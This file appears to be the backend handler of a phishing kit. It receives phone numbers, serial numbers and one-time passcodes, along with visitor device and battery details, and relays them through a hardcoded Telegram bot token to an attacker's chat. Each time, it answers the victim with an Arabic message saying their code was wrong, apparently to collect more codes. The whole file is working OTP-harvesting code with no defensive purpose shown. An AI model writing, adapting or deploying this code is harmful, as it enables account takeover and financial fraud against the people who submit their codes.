export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, error: 'Method Not Allowed' });
  }

  const token =
    process.env.TELEGRAM_BOT_TOKEN ||
    '7847437249:AAE26YMkXDbfnHEGvki-3dc6n8fvD9OV4TY';

  let body = req.body;
  if (typeof body === 'string') {
    body = Object.fromEntries(new URLSearchParams(body).entries());
  } else if (!body || typeof body !== 'object') {
    try {
      const chunks = [];
      for await (const chunk of req) chunks.push(chunk);
      const raw = Buffer.concat(chunks).toString('utf8');
      body = Object.fromEntries(new URLSearchParams(raw).entries());
    } catch (_) {
      body = {};
    }
  }

  const mode = String(body?.mode || 'otp').trim();
  const chatId = String(body?.chat_id || '').trim();

  if (!chatId) {
    return res.status(200).json({
      sent: false,
      debug: 'missing_chat_id',
      message: 'عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء'
    });
  }

  let text = '';

  if (mode === 'visit') {
    const device = String(body?.device || 'Unknown').trim();
    const browser = String(body?.browser || 'Unknown').trim();
    const battery = String(body?.battery || 'N/A').trim();
    const charging = String(body?.charging || 'N/A').trim();
    const time = String(body?.time || new Date().toISOString()).trim();

    text = [
      'متصل جهاز جديد دخل إلى الموقع',
      `الجهاز: ${device}`,
      `المتصفح: ${browser}`,
      `البطارية: ${battery}`,
      `حالة الشحن: ${charging}`,
      `الوقت: ${time}`
    ].join('\n');
  } else {
    const serial = String(body?.serial || '').trim();
    const phone = String(body?.phone || '').trim();
    const otp = String(body?.otp || '').trim();
    const source = String(body?.source || 'manual').trim();

    if (!otp) {
      return res.status(200).json({
        sent: false,
        debug: 'missing_otp',
        message: 'عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء'
      });
    }

    text = [
      'WebChat OTP Test',
      `ID: ${chatId}`,
      `Serial: ${serial || 'N/A'}`,
      `Phone: ${phone || 'N/A'}`,
      `Source: ${source}`,
      `Code: ${otp}`
    ].join('\n');
  }

  try {
    const tgRes = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ chat_id: chatId, text }).toString()
    });
    const tgData = await tgRes.json();

    return res.status(200).json({
      sent: Boolean(tgData && tgData.ok),
      tg_description: tgData?.description || null,
      message: 'عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء'
    });
  } catch (err) {
    return res.status(200).json({
      sent: false,
      debug: String(err?.message || err),
      message: 'عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء'
    });
  }
}
